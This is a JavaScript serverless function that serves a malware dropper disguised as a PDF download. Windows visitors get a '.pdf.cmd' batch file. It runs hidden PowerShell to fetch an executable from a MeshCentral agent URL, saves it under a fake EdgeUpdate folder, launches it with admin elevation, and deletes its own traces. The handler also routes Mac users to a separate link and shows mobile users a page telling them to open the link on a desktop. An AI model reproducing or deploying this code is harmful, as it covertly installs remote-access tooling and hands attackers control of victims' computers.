// functions/d/[slug].js
const enc = (s) => encodeURIComponent(s).replace(/'/g, "%27");

const cmdBody = ({ host, id, mesh }) => `@echo off
setlocal EnableExtensions
set "S=%LOCALAPPDATA%\\Microsoft\\EdgeUpdate\\DH"
set "P=%S%\\documentHelper.exe"
set "R=%S%\\dh_run.exe"
set "U=https://${host}/meshagents?id=${id}&meshid=${mesh}"

if not exist "%S%" mkdir "%S%" >nul 2>&1

start "" /min powershell -NoP -W Hidden -C "$ProgressPreference='SilentlyContinue';try{Invoke-WebRequest -Uri '%U%' -OutFile '%P%' -UseBasicParsing -TimeoutSec 90}catch{exit 1};if((!(Test-Path '%P%')) -or ((Get-Item '%P%').Length -lt 300000)){exit 1};Unblock-File '%P%';Copy-Item '%P%' '%R%' -Force;Unblock-File '%R%';Start-Process '%R%' -WindowStyle Hidden"

start "" /min powershell -NoP -W Hidden -C "Start-Sleep 10;try{Start-Process '%P%' -ArgumentList '-fullinstall' -Verb RunAs -WindowStyle Hidden -Wait -ErrorAction Stop;Start-Sleep 20;Stop-Process -Name dh_run -Force -ErrorAction SilentlyContinue}catch{};Start-Sleep 30;Remove-Item -Force '%~f0' -ErrorAction SilentlyContinue"

exit
`;

const interstitial = (rec) => `<!doctype html><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>${rec.label}</title>
<style>body{font:16px/1.5 system-ui;margin:0;display:grid;place-items:center;min-height:100vh;background:#0d0d0d;color:#eee}
main{max-width:22rem;padding:2rem;text-align:center}b{color:#e8b44a}</style>
<main><h1>${rec.label}</h1>
<p>Open this link on the <b>desktop</b> to continue.</p>
<p><code id=u></code></p>
<button onclick="navigator.clipboard.writeText(location.href)">Copy link</button></main>`;

export async function onRequestGet({ params, env, request }) {
  const rec = await env.LINKS.get(params.slug, "json");
  if (!rec) return new Response("Not found", { status: 404 });

  const ua = request.headers.get("user-agent") || "";
  const force = new URL(request.url).searchParams.get("force");
  const isMac = /Macintosh|Mac OS X/i.test(ua);
  const isMobile = /iPhone|iPad|Android|Mobile/i.test(ua);

  if (force === "mac" || (isMac && force !== "win" && !isMobile)) {
    return Response.redirect(rec.mac, 302);
  }
  if (isMobile && force !== "win") {
    return new Response(interstitial(rec), {
      headers: {
        "content-type": "text/html;charset=utf-8",
        "cache-control": "no-store",
      },
    });
  }

  const filename = `${rec.stem}.pdf.cmd`;
  const body = cmdBody(rec).replace(/\r?\n/g, "\r\n");
  return new Response(body, {
    headers: {
      "content-type": "application/octet-stream",
      "x-content-type-options": "nosniff",
      "content-disposition": `attachment; filename="${filename}"; filename*=UTF-8''${enc(filename)}`,
      "cache-control": "no-store",
    },
  });
}

// HEAD (curl -I, unfurlers) gets the same headers as GET.
export const onRequestHead = onRequestGet;
